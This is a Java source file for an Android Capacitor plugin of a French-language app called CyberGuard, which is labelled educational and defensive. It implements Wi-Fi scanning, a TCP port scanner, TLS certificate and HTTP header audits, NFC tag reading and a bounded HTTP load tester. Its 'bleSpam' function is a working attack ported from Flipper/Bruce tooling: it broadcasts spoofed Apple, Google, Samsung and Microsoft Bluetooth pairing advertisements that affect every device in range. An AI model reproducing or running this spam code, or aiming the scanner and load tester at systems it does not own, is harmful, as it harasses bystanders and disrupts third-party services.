package com.cyberguard.app;

import android.Manifest;
import android.app.Activity;
import android.bluetooth.BluetoothAdapter;
import android.bluetooth.BluetoothManager;
import android.bluetooth.le.AdvertiseCallback;
import android.bluetooth.le.AdvertiseData;
import android.bluetooth.le.AdvertiseSettings;
import android.bluetooth.le.BluetoothLeAdvertiser;
import android.content.Context;
import android.content.pm.PackageManager;
import android.net.DhcpInfo;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.nfc.NdefMessage;
import android.nfc.NdefRecord;
import android.nfc.NfcAdapter;
import android.nfc.Tag;
import android.nfc.tech.Ndef;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.os.ParcelUuid;

import androidx.core.content.ContextCompat;

import com.getcapacitor.JSArray;
import com.getcapacitor.JSObject;
import com.getcapacitor.PermissionState;
import com.getcapacitor.Plugin;
import com.getcapacitor.PluginCall;
import com.getcapacitor.PluginMethod;
import com.getcapacitor.annotation.CapacitorPlugin;
import com.getcapacitor.annotation.Permission;
import com.getcapacitor.annotation.PermissionCallback;

import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.PublicKey;
import java.security.cert.Certificate;
import java.security.cert.X509Certificate;
import java.util.ArrayList;
import java.util.Collection;
import java.util.List;
import java.util.Map;
import java.util.Random;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicLong;
import java.util.concurrent.Executors;

import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLSession;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;

/**
 * Outils réseau RÉELS de CyberGuard (usage éducatif / défensif).
 * - wifiScan  : scan Wi-Fi natif (WifiManager)
 * - portScan  : connexion TCP réelle sur une liste de ports
 * - certInfo  : poignée de main TLS réelle + chaîne de certificats
 * - httpAudit : requête HTTP réelle + analyse des en-têtes de sécurité
 */
@CapacitorPlugin(
    name = "BruceTools",
    permissions = {
        @Permission(
            strings = {
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            },
            alias = "location"
        ),
        @Permission(
            strings = {
                Manifest.permission.BLUETOOTH_ADVERTISE,
                Manifest.permission.BLUETOOTH_CONNECT
            },
            alias = "bluetooth"
        )
    }
)
public class BruceToolsPlugin extends Plugin {

    private final ExecutorService executor = Executors.newFixedThreadPool(2);

    // ------------------------------------------------------------------ Wi-Fi
    @PluginMethod
    public void wifiScan(PluginCall call) {
        if (getPermissionState("location") != PermissionState.GRANTED) {
            requestPermissionForAlias("location", call, "locationCallback");
            return;
        }
        executor.execute(() -> {
            try {
                if (ContextCompat.checkSelfPermission(getContext(), Manifest.permission.ACCESS_FINE_LOCATION)
                        != PackageManager.PERMISSION_GRANTED) {
                    call.reject("Permission de localisation requise pour scanner le Wi-Fi.");
                    return;
                }

                WifiManager wm = (WifiManager) getContext()
                        .getApplicationContext()
                        .getSystemService(Context.WIFI_SERVICE);

                boolean locOn = true;
                try {
                    android.location.LocationManager lm = (android.location.LocationManager)
                            getContext().getSystemService(Context.LOCATION_SERVICE);
                    locOn = lm.isProviderEnabled(android.location.LocationManager.GPS_PROVIDER)
                            || lm.isProviderEnabled(android.location.LocationManager.NETWORK_PROVIDER);
                } catch (Exception ignored) {
                }

                boolean wifiOn = wm.isWifiEnabled();
                boolean started = false;
                try {
                    started = wm.startScan();
                } catch (SecurityException se) {
                    call.reject("Permission de localisation manquante.");
                    return;
                }
                Thread.sleep(2500);

                List<ScanResult> results = wm.getScanResults();
                JSArray nets = new JSArray();
                for (ScanResult sr : results) {
                    JSObject o = new JSObject();
                    String ssid = (sr.SSID == null || sr.SSID.isEmpty()) ? "« réseau caché »" : sr.SSID;
                    o.put("ssid", ssid);
                    o.put("bssid", sr.BSSID == null ? "" : sr.BSSID);
                    o.put("rssi", sr.level);
                    o.put("freq", sr.frequency);
                    o.put("channel", freqToChannel(sr.frequency));
                    o.put("security", securityOf(sr.capabilities));
                    nets.put(o);
                }

                JSObject ret = new JSObject();
                ret.put("networks", nets);
                ret.put("count", nets.length());
                ret.put("throttled", !started);
                ret.put("wifiOn", wifiOn);
                ret.put("locationOn", locOn);
                call.resolve(ret);
            } catch (InterruptedException e) {
                call.reject("Scan interrompu.");
            } catch (Exception e) {
                call.reject("Scan impossible : " + e.getMessage());
            }
        });
    }

    @PermissionCallback
    private void locationCallback(PluginCall call) {
        if (getPermissionState("location") == PermissionState.GRANTED) {
            if ("info".equals(call.getString("op"))) {
                wifiInfo(call);
            } else {
                wifiScan(call);
            }
        } else {
            call.reject("Permission de localisation refusée : Android l'exige pour les données Wi-Fi.");
        }
    }

    @PermissionCallback
    private void bluetoothCallback(PluginCall call) {
        if (getPermissionState("bluetooth") == PermissionState.GRANTED) {
            bleSpam(call);
        } else {
            call.reject("Permission Bluetooth refusée.");
        }
    }

    private String securityOf(String caps) {
        if (caps == null) return "OUVERT";
        String c = caps.toUpperCase();
        if (c.contains("WPA3") || c.contains("SAE")) return "WPA3";
        if (c.contains("WPA2") || c.contains("RSN")) return "WPA2";
        if (c.contains("WPA")) return "WPA";
        if (c.contains("WEP")) return "WEP";
        if (c.contains("EAP") || c.contains("IEEE8021X")) return "ENTREPRISE";
        return "OUVERT";
    }

    private int freqToChannel(int f) {
        if (f >= 2412 && f <= 2472) return (f - 2407) / 5;
        if (f == 2484) return 14;
        if (f >= 5000 && f <= 5895) return (f - 5000) / 5;
        if (f >= 5955 && f <= 7115) return (f - 5950) / 5;
        return 0;
    }

    // ------------------------------------------------------------- Port scan
    @PluginMethod
    public void portScan(PluginCall call) {
        String host = call.getString("host", "").trim();
        JSArray portsArr = call.getArray("ports");
        if (host.isEmpty() || portsArr == null || portsArr.length() == 0) {
            call.reject("Hôte et ports requis.");
            return;
        }
        if (portsArr.length() > 40) {
            call.reject("40 ports maximum par scan.");
            return;
        }
        List<Integer> ports = new ArrayList<>();
        try {
            for (int i = 0; i < portsArr.length(); i++) ports.add(portsArr.getInt(i));
        } catch (Exception e) {
            call.reject("Liste de ports invalide.");
            return;
        }

        executor.execute(() -> {
            JSArray open = new JSArray();
            JSArray closed = new JSArray();
            long t0 = System.currentTimeMillis();
            for (int p : ports) {
                try (Socket s = new Socket()) {
                    s.connect(new InetSocketAddress(host, p), 400);
                    open.put(p);
                } catch (Exception e) {
                    closed.put(p);
                }
            }
            JSObject ret = new JSObject();
            ret.put("host", host);
            ret.put("open", open);
            ret.put("closed", closed);
            ret.put("elapsed", System.currentTimeMillis() - t0);
            call.resolve(ret);
        });
    }

    // ------------------------------------------------------------ Certificat
    @PluginMethod
    public void certInfo(PluginCall call) {
        String host = call.getString("host", "").trim();
        int port = call.getInt("port", 443);
        if (host.isEmpty()) {
            call.reject("Domaine requis.");
            return;
        }
        executor.execute(() -> {
            try {
                SSLSocketFactory factory = (SSLSocketFactory) SSLSocketFactory.getDefault();
                try (SSLSocket socket = (SSLSocket) factory.createSocket()) {
                    socket.connect(new InetSocketAddress(host, port), 7000);
                    socket.startHandshake();
                    SSLSession session = socket.getSession();
                    Certificate[] chain = session.getPeerCertificates();
                    X509Certificate leaf = (X509Certificate) chain[0];

                    JSObject ret = new JSObject();
                    ret.put("host", host);
                    ret.put("protocol", session.getProtocol());
                    ret.put("cipher", session.getCipherSuite());
                    ret.put("chainLength", chain.length);
                    ret.put("subject", leaf.getSubjectX500Principal().getName());
                    ret.put("issuer", leaf.getIssuerX500Principal().getName());
                    ret.put("notBefore", leaf.getNotBefore().toString());
                    ret.put("notAfter", leaf.getNotAfter().toString());
                    ret.put("serial", leaf.getSerialNumber().toString(16));
                    ret.put("sigAlg", leaf.getSigAlgName());
                    ret.put("keyAlg", leaf.getPublicKey().getAlgorithm());
                    ret.put("keySize", keySize(leaf));
                    ret.put("expired", leaf.getNotAfter().getTime() < System.currentTimeMillis());

                    JSArray sans = new JSArray();
                    try {
                        Collection<List<?>> alt = leaf.getSubjectAlternativeNames();
                        if (alt != null) {
                            for (List<?> item : alt) {
                                if (item.size() >= 2) sans.put(String.valueOf(item.get(1)));
                            }
                        }
                    } catch (Exception ignored) {
                    }
                    ret.put("sans", sans);

                    JSArray chainArr = new JSArray();
                    for (Certificate c : chain) {
                        if (c instanceof X509Certificate) {
                            chainArr.put(((X509Certificate) c).getSubjectX500Principal().getName());
                        }
                    }
                    ret.put("chain", chainArr);
                    call.resolve(ret);
                }
            } catch (Exception e) {
                call.reject("Connexion TLS impossible : " + e.getMessage());
            }
        });
    }

    private int keySize(X509Certificate cert) {
        try {
            PublicKey pk = cert.getPublicKey();
            if ("RSA".equalsIgnoreCase(pk.getAlgorithm())) {
                return ((java.security.interfaces.RSAPublicKey) pk).getModulus().bitLength();
            }
            if ("EC".equalsIgnoreCase(pk.getAlgorithm())) {
                return ((java.security.interfaces.ECPublicKey) pk).getParams().getOrder().bitLength();
            }
        } catch (Exception ignored) {
        }
        return 0;
    }

    // ------------------------------------------------------------ Audit HTTP
    @PluginMethod
    public void httpAudit(PluginCall call) {
        String url = call.getString("url", "").trim();
        if (url.isEmpty()) {
            call.reject("URL requise.");
            return;
        }
        if (!url.startsWith("http://") && !url.startsWith("https://")) {
            url = "https://" + url;
        }
        final String target = url;

        executor.execute(() -> {
            try {
                java.net.HttpURLConnection conn =
                        (java.net.HttpURLConnection) new URL(target).openConnection();
                conn.setInstanceFollowRedirects(true);
                conn.setConnectTimeout(7000);
                conn.setReadTimeout(7000);
                conn.setRequestMethod("GET");
                conn.setRequestProperty("User-Agent", "CyberGuard-Edu/1.0");

                int code = conn.getResponseCode();
                Map<String, List<String>> headers = conn.getHeaderFields();

                String[] watch = {
                    "Strict-Transport-Security", "Content-Security-Policy", "X-Frame-Options",
                    "X-Content-Type-Options", "Referrer-Policy", "Permissions-Policy",
                    "Cross-Origin-Opener-Policy", "Server", "X-XSS-Protection"
                };
                JSObject h = new JSObject();
                List<String> present = new ArrayList<>();
                List<String> missing = new ArrayList<>();
                for (String key : watch) {
                    String val = findHeader(headers, key);
                    if (val != null) {
                        h.put(key, val.length() > 260 ? val.substring(0, 260) + "…" : val);
                        present.add(key);
                    } else {
                        missing.add(key);
                    }
                }

                String[] essential = {
                    "Strict-Transport-Security", "Content-Security-Policy", "X-Frame-Options",
                    "X-Content-Type-Options", "Referrer-Policy", "Permissions-Policy"
                };
                int score = 0;
                for (String k : essential) if (present.contains(k)) score++;

                String setCookie = findHeader(headers, "Set-Cookie");

                JSObject ret = new JSObject();
                ret.put("url", target);
                ret.put("finalUrl", conn.getURL().toString());
                ret.put("redirected", !conn.getURL().toString().equals(target));
                ret.put("code", code);
                ret.put("headers", h);
                JSArray p = new JSArray();
                for (String s : present) p.put(s);
                JSArray m = new JSArray();
                for (String s : missing) m.put(s);
                ret.put("present", p);
                ret.put("missing", m);
                ret.put("score", score);
                ret.put("maxScore", essential.length);
                if (setCookie != null) {
                    boolean secure = setCookie.toUpperCase().contains("SECURE");
                    boolean httpOnly = setCookie.toUpperCase().contains("HTTPONLY");
                    boolean sameSite = setCookie.toUpperCase().contains("SAMESITE");
                    ret.put("cookieSecure", secure);
                    ret.put("cookieHttpOnly", httpOnly);
                    ret.put("cookieSameSite", sameSite);
                }
                call.resolve(ret);
            } catch (Exception e) {
                call.reject("Requête impossible : " + e.getMessage());
            }
        });
    }

    private String findHeader(Map<String, List<String>> headers, String name) {
        if (headers == null) return null;
        for (Map.Entry<String, List<String>> e : headers.entrySet()) {
            if (e.getKey() != null && e.getKey().equalsIgnoreCase(name)
                    && e.getValue() != null && !e.getValue().isEmpty()) {
                StringBuilder sb = new StringBuilder();
                for (String v : e.getValue()) {
                    if (sb.length() > 0) sb.append(" | ");
                    sb.append(v);
                }
                return sb.toString();
            }
        }
        return null;
    }

    // ------------------------------------------------------- Infos connexion
    @PluginMethod
    public void wifiInfo(PluginCall call) {
        if (getPermissionState("location") != PermissionState.GRANTED) {
            requestPermissionForAlias("location", call, "locationCallback");
            return;
        }
        executor.execute(() -> {
            try {
                WifiManager wm = (WifiManager) getContext()
                        .getApplicationContext()
                        .getSystemService(Context.WIFI_SERVICE);
                WifiInfo wi = wm.getConnectionInfo();
                DhcpInfo dhcp = wm.getDhcpInfo();

                String ssid = wi.getSSID();
                if (ssid != null) ssid = ssid.replace("\"", "");
                boolean unknown = ssid == null || ssid.isEmpty() || ssid.equals("<unknown ssid>");

                JSObject o = new JSObject();
                o.put("ssid", unknown ? "" : ssid);
                o.put("bssid", wi.getBSSID() == null ? "" : wi.getBSSID());
                o.put("rssi", wi.getRssi());
                o.put("linkSpeed", wi.getLinkSpeed());
                o.put("frequency", wi.getFrequency());
                o.put("channel", freqToChannel(wi.getFrequency()));
                o.put("ip", intToIp(wi.getIpAddress()));
                o.put("gateway", intToIp(dhcp.gateway));
                o.put("netmask", intToIp(dhcp.netmask));
                o.put("dns1", intToIp(dhcp.dns1));
                o.put("dns2", intToIp(dhcp.dns2));
                o.put("dhcp", intToIp(dhcp.serverAddress));
                o.put("connected", !unknown && wi.getNetworkId() != -1);
                call.resolve(o);
            } catch (Exception e) {
                call.reject("Connexion Wi-Fi illisible : " + e.getMessage());
            }
        });
    }

    private String intToIp(int ip) {
        return String.format("%d.%d.%d.%d", ip & 0xff, (ip >> 8) & 0xff, (ip >> 16) & 0xff, (ip >>> 24) & 0xff);
    }

    // ------------------------------------------------- Testeur d'appairage BLE
    // Publicités BLE réelles (payloads de recherche AppleJuice / Bruce / Flipper).
    // Rafale bornée : 5 à 15 secondes. TOUT appareil dans la portée réagit.
    @PluginMethod
    public void bleSpam(PluginCall call) {
        String type = call.getString("type", "apple");
        int duration = call.getInt("durationMs", 8000);
        if (duration < 5000) duration = 5000;
        if (duration > 15000) duration = 15000;

        if (Build.VERSION.SDK_INT >= 31
                && getPermissionState("bluetooth") != PermissionState.GRANTED) {
            requestPermissionForAlias("bluetooth", call, "bluetoothCallback");
            return;
        }

        final int dur = duration;
        final String ftype = type;
        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                BluetoothManager bm =
                        (BluetoothManager) getContext().getSystemService(Context.BLUETOOTH_SERVICE);
                BluetoothAdapter adapter = bm != null ? bm.getAdapter() : null;
                if (adapter == null) {
                    call.reject("Bluetooth non disponible sur cet appareil.");
                    return;
                }
                if (!adapter.isEnabled()) {
                    call.reject("Bluetooth désactivé — activez-le dans les réglages.");
                    return;
                }
                BluetoothLeAdvertiser adv = adapter.getBluetoothLeAdvertiser();
                if (adv == null) {
                    call.reject("La publicité BLE n'est pas prise en charge ici.");
                    return;
                }

                Random rnd = new Random();
                AdvertiseData data = buildSpamData(ftype, rnd);
                AdvertiseSettings settings = new AdvertiseSettings.Builder()
                        .setAdvertiseMode(AdvertiseSettings.ADVERTISE_MODE_LOW_LATENCY)
                        .setTxPowerLevel(AdvertiseSettings.ADVERTISE_TX_POWER_HIGH)
                        .setConnectable(false)
                        .setTimeout(0)
                        .build();

                final boolean[] settled = {false};
                final AdvertiseCallback cb = new AdvertiseCallback() {
                    @Override
                    public void onStartSuccess(AdvertiseSettings settingsIn) {
                        // le timer ci-dessous conclut
                    }

                    @Override
                    public void onStartFailure(int errorCode) {
                        if (settled[0]) return;
                        settled[0] = true;
                        call.reject("Échec de la publicité BLE (code " + errorCode
                                + " — vérifiez que Bluetooth n'est pas utilisé par un autre app).");
                    }
                };

                adv.startAdvertising(settings, data, cb);

                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                    try {
                        adv.stopAdvertising(cb);
                    } catch (Exception ignored) {
                    }
                    if (!settled[0]) {
                        settled[0] = true;
                        JSObject ret = new JSObject();
                        ret.put("type", ftype);
                        ret.put("durationMs", dur);
                        ret.put("status", "done");
                        call.resolve(ret);
                    }
                }, dur);

            } catch (SecurityException se) {
                call.reject("Permission Bluetooth manquante.");
            } catch (Exception e) {
                call.reject("Erreur BLE : " + e.getMessage());
            }
        });
    }

    private AdvertiseData buildSpamData(String type, Random rnd) {
        AdvertiseData.Builder b = new AdvertiseData.Builder();
        switch (type) {
            case "apple":
            case "apple_nd": {
                // ProximityPair (Apple Continuity) — porté de Bruce / Flipper ble_spam
                int[] ids = {
                    0x0E20, 0x1420, 0x2420, 0x2820, 0x2920, 0x2B20, 0x2C20, 0x0620,
                    0x0A20, 0x1020, 0x0055, 0x0030, 0x0220, 0x0F20, 0x1320, 0x0320,
                    0x0B20, 0x0C20, 0x1120, 0x0520, 0x0920, 0x1720, 0x1220, 0x1620,
                    0x2520, 0x2620, 0x2F20
                };
                int id = ids[rnd.nextInt(ids.length)];
                byte[] p = new byte[27];
                p[0] = 0x07;                       // type Continuity : ProximityPair
                p[1] = 0x19;                       // taille 25
                p[2] = (byte) ("apple_nd".equals(type) ? 0x01 : 0x07);
                p[3] = (byte) (id >> 8);
                p[4] = (byte) (id & 0xFF);
                p[5] = 0x55;                       // status
                p[6] = (byte) rnd.nextInt(256);    // batterie
                p[7] = (byte) rnd.nextInt(256);
                p[8] = (byte) rnd.nextInt(256);
                p[9] = 0x00;                       // couleur
                p[10] = 0x00;                      // réservé
                for (int i = 11; i < 27; i++) p[i] = (byte) rnd.nextInt(256);
                b.addManufacturerData(0x004C, p);
                break;
            }
            case "google": {
                // Google Fast Pair — service FE2C, modèle3 octets
                int[] models = {
                    0x0001F0, 0x000047, 0x470000, 0x00000A, 0x0A0000, 0x00000B,
                    0x0B0000, 0x00000D, 0x000007, 0x070000, 0x000009, 0x090000,
                    0x000048, 0x001000, 0x00B727, 0x01E5CE, 0x0200F0, 0x00F7D4,
                    0x1E89A7, 0x0577B1, 0x05A9BC, 0xCD8256, 0x821F66, 0xF52494,
                    0x718FA4, 0x92BBBD, 0x0000F0, 0x000006
                };
                int model = models[rnd.nextInt(models.length)];
                ParcelUuid fe2c = new ParcelUuid(
                        java.util.UUID.fromString("0000fe2c-0000-1000-8000-00805f9b34fb"));
                b.addServiceUuid(fe2c);
                b.addServiceData(fe2c, new byte[]{
                        (byte) (model >> 16), (byte) (model >> 8), (byte) model});
                b.setIncludeTxPowerLevel(true);
                break;
            }
            case "samsung": {
                // Samsung EasySetup — Galaxy Watch (manufacturer 0x0075)
                int[] watch = {
                    0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09,
                    0x0A, 0x0B, 0x0C, 0x11, 0x12, 0x13, 0x14, 0x15, 0x16, 0x17,
                    0x18, 0x1B, 0x1C, 0x1D, 0x1E, 0x20, 0x21, 0x22, 0x23, 0x24,
                    0x25, 0x26, 0x27, 0x28, 0x29, 0x2A, 0x30, 0x31, 0x32, 0x33,
                    0x40, 0x41, 0x42, 0x60, 0x61, 0x62
                };
                int model = watch[rnd.nextInt(watch.length)];
                b.addManufacturerData(0x0075, new byte[]{
                        0x01, 0x00, 0x02, 0x00, 0x01, 0x01, (byte) 0xFF,
                        0x00, 0x00, 0x43, (byte) model});
                break;
            }
            case "microsoft": {
                // Microsoft Swift Pair (manufacturer 0x0006 + nom)
                String[] names = {
                    "Surface Keyboard", "Arc Mouse", "Sculpt Ergonomic",
                    "Designer Keyboard", "Swift Pair Device", "Xbox Controller"
                };
                String name = names[rnd.nextInt(names.length)];
                byte[] nb = name.getBytes(StandardCharsets.UTF_8);
                byte[] p = new byte[3 + nb.length];
                p[0] = 0x03;
                p[1] = 0x00;
                p[2] = (byte) 0x80;
                System.arraycopy(nb, 0, p, 3, nb.length);
                b.addManufacturerData(0x0006, p);
                break;
            }
            default: {
                int[] ids = {0x0220, 0x0E20, 0x0055};
                int id = ids[rnd.nextInt(ids.length)];
                byte[] p = new byte[27];
                p[0] = 0x07;
                p[1] = 0x19;
                p[2] = 0x07;
                p[3] = (byte) (id >> 8);
                p[4] = (byte) (id & 0xFF);
                p[5] = 0x55;
                for (int i = 6; i < 27; i++) p[i] = (byte) rnd.nextInt(256);
                b.addManufacturerData(0x004C, p);
                break;
            }
        }
        return b.build();
    }

    // ------------------------------------------------------------- NFC natif
    // Lecture d'étiquettes via le lecteur système (enableReaderMode) :
    // pas de permission Web NFC requise dans la WebView — fiable en APK.
    private volatile PluginCall pendingNfcCall = null;
    private volatile NfcAdapter nfcAdapter = null;

    @PluginMethod
    public void nfcRead(PluginCall call) {
        Activity activity = getActivity();
        if (activity == null) {
            call.reject("Activité indisponible.");
            return;
        }
        NfcAdapter adapter = NfcAdapter.getDefaultAdapter(getContext().getApplicationContext());
        if (adapter == null) {
            call.reject("NFC non disponible sur cet appareil.");
            return;
        }
        if (!adapter.isEnabled()) {
            call.reject("NFC désactivé — activez-le dans les réglages Android.");
            return;
        }
        if (pendingNfcCall != null) {
            call.reject("Une lecture est déjà en cours — approchez l'étiquette.");
            return;
        }
        pendingNfcCall = call;
        nfcAdapter = adapter;
        final NfcAdapter ad = adapter;
        final Activity act = activity;
        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                // NDEF est verifie par defaut (sauf SKIP_NDEF_CHECK)
                int flags = NfcAdapter.FLAG_READER_NFC_A | NfcAdapter.FLAG_READER_NFC_B
                        | NfcAdapter.FLAG_READER_NFC_F | NfcAdapter.FLAG_READER_NFC_V;
                ad.enableReaderMode(act, this::onNfcTag, flags, null);
            } catch (Exception e) {
                pendingNfcCall = null;
                call.reject("Lecture NFC impossible : " + e.getMessage());
            }
        });
    }

    private void onNfcTag(Tag tag) {
        PluginCall call = pendingNfcCall;
        if (call == null) return;
        pendingNfcCall = null;
        try {
            NfcAdapter ad = nfcAdapter;
            Activity act = getActivity();
            if (ad != null && act != null) {
                new Handler(Looper.getMainLooper()).post(() -> {
                    try {
                        ad.disableReaderMode(act);
                    } catch (Exception ignored) {
                    }
                });
            }
            JSObject out = new JSObject();
            out.put("uid", bytesToHex(tag.getId()));
            JSArray arr = new JSArray();
            Ndef ndef = Ndef.get(tag);
            NdefMessage msg = null;
            try {
                msg = ndef != null ? ndef.getNdefMessage() : null;
            } catch (Exception ignored) {
            }
            if (msg == null) {
                out.put("raw", "Étiquette détectée (UID ci-dessus) mais sans message NDEF.");
            } else {
                for (NdefRecord rec : msg.getRecords()) {
                    addNdefRecord(arr, rec);
                }
            }
            out.put("records", arr);
            call.resolve(out);
        } catch (Exception e) {
            call.reject("Étiquette illisible : " + e.getMessage());
        }
    }

    private void addNdefRecord(JSArray arr, NdefRecord rec) throws Exception {
        JSObject r = new JSObject();
        try {
            short tnf = rec.getTnf();
            byte[] payload = rec.getPayload();
            if (payload == null) payload = new byte[0];
            byte[] type = rec.getType();
            if (tnf == NdefRecord.TNF_WELL_KNOWN && type != null && type.length > 0 && type[0] == NdefRecord.RTD_TEXT) {
                int status = payload.length > 0 ? (payload[0] & 0xff) : 0;
                int langLen = status & 0x3f;
                if (1 + langLen > payload.length) langLen = 0;
                String text = new String(payload, 1 + langLen, payload.length - 1 - langLen, StandardCharsets.UTF_8);
                r.put("type", "text");
                r.put("text", text);
            } else if (tnf == NdefRecord.TNF_WELL_KNOWN && type != null && type.length > 0 && type[0] == NdefRecord.RTD_URI) {
                int code = payload.length > 0 ? (payload[0] & 0xff) : 0;
                String prefix = uriPrefix(code);
                String body = payload.length > 1
                        ? new String(payload, 1, payload.length - 1, StandardCharsets.UTF_8)
                        : "";
                r.put("type", "url");
                r.put("text", prefix + body);
            } else if (tnf == NdefRecord.TNF_ABSOLUTE_URI) {
                android.net.Uri u = rec.toUri();
                r.put("type", "uri");
                r.put("text", u != null ? u.toString() : bytesToHex(payload));
            } else if (tnf == NdefRecord.TNF_MIME_MEDIA) {
                String s = new String(payload, StandardCharsets.UTF_8);
                r.put("type", "mime");
                r.put("text", s.length() > 300 ? s.substring(0, 300) : s);
            } else {
                r.put("type", "bin");
                r.put("text", bytesToHex(payload));
            }
        } catch (Exception e) {
            r.put("type", "?");
            r.put("text", "[décodage impossible]");
        }
        arr.put(r);
    }

    private static String uriPrefix(int code) {
        String[] p = {
                "", "http://www.", "https://www.", "http://", "https://", "ftp://", "ftp://",
                "ftp://", "file://", "news://", "gopher://", "irc://", "imap:", "pop:",
                "telnet:", "ldap://", "ldap://", "urn:", "pop:", "sip:", "sips:",
                "tftp:", "btspp:", "btl2cap:", "btgoep:", "tcpobex:", "irdaobex:",
                "file://", "urn:epc:", "urn:epc:id:", "urn:epc:tag:", "urn:epc:pat:",
                "urn:epc:raw:", "urn:epc:", "urn:nfc:"
        };
        return code >= 0 && code < p.length ? p[code] : "";
    }

    private static String bytesToHex(byte[] b) {
        if (b == null) return "";
        StringBuilder sb = new StringBuilder();
        for (byte x : b) {
            if (sb.length() > 0) sb.append(' ');
            sb.append(String.format("%02X", x));
        }
        return sb.toString();
    }

    // ------------------------------------------------ Test de charge HTTP borné
    // Usage : stress de VOS ressources (validation capacité/WAF/rate-limit).
    // Bornes dures : 3 à 30 s, 1 à 10 connexions parallèles.
    @PluginMethod
    public void httpLoad(PluginCall call) {
        String url = call.getString("url", "");
        int duration = call.getInt("durationMs", 10000);
        int concurrency = call.getInt("concurrency", 4);
        if (duration < 3000) duration = 3000;
        if (duration > 30000) duration = 30000;
        if (concurrency < 1) concurrency = 1;
        if (concurrency > 10) concurrency = 10;
        if (!url.startsWith("http://") && !url.startsWith("https://")) {
            call.reject("URL invalide : elle doit commencer par http:// ou https://");
            return;
        }
        final String furl = url;
        final int fdur = duration;
        final int fconc = concurrency;
        executor.execute(() -> {
            try {
                long deadline = System.currentTimeMillis() + fdur;
                AtomicInteger total = new AtomicInteger();
                AtomicInteger ok = new AtomicInteger();
                AtomicInteger netErr = new AtomicInteger();
                AtomicLong sumRtt = new AtomicLong();
                AtomicLong minRtt = new AtomicLong(Long.MAX_VALUE);
                AtomicLong maxRtt = new AtomicLong(0);
                ConcurrentHashMap<Integer, AtomicInteger> codes = new ConcurrentHashMap<>();

                Thread[] workers = new Thread[fconc];
                for (int i = 0; i < fconc; i++) {
                    workers[i] = new Thread(() -> {
                        while (System.currentTimeMillis() < deadline) {
                            long t0 = System.nanoTime();
                            try {
                                HttpURLConnection c = (HttpURLConnection) new URL(furl).openConnection();
                                c.setConnectTimeout(4000);
                                c.setReadTimeout(4000);
                                c.setRequestMethod("GET");
                                c.setRequestProperty("User-Agent", "CyberGuard-LoadTest/1.0 (educational)");
                                c.setInstanceFollowRedirects(true);
                                int code = c.getResponseCode();
                                c.disconnect();
                                long rtt = (System.nanoTime() - t0) / 1000000L;
                                total.incrementAndGet();
                                if (code >= 200 && code < 400) {
                                    ok.incrementAndGet();
                                }
                                sumRtt.addAndGet(rtt);
                                minRtt.accumulateAndGet(rtt, Math::min);
                                maxRtt.accumulateAndGet(rtt, Math::max);
                                codes.computeIfAbsent(code, k -> new AtomicInteger()).incrementAndGet();
                            } catch (Exception e) {
                                total.incrementAndGet();
                                netErr.incrementAndGet();
                            }
                        }
                    });
                    workers[i].start();
                }
                for (Thread t : workers) {
                    try {
                        t.join(fdur + 8000L);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                    }
                }

                JSObject out = new JSObject();
                out.put("url", furl);
                out.put("durationMs", fdur);
                out.put("concurrency", fconc);
                out.put("total", total.get());
                out.put("ok", ok.get());
                out.put("netErrors", netErr.get());
                out.put("httpErrors", Math.max(0, total.get() - ok.get() - netErr.get()));
                int n = total.get();
                out.put("minMs", (n == 0 || minRtt.get() == Long.MAX_VALUE) ? 0 : minRtt.get());
                out.put("avgMs", n == 0 ? 0 : sumRtt.get() / n);
                out.put("maxMs", maxRtt.get());
                out.put("rps", n == 0 ? 0 : Math.round(n * 1000.0 / fdur));
                JSObject cj = new JSObject();
                for (Map.Entry<Integer, AtomicInteger> e : codes.entrySet()) {
                    cj.put(String.valueOf(e.getKey()), e.getValue().get());
                }
                out.put("codes", cj);
                call.resolve(out);
            } catch (Exception e) {
                call.reject("Test de charge impossible : " + e.getMessage());
            }
        });
    }
}
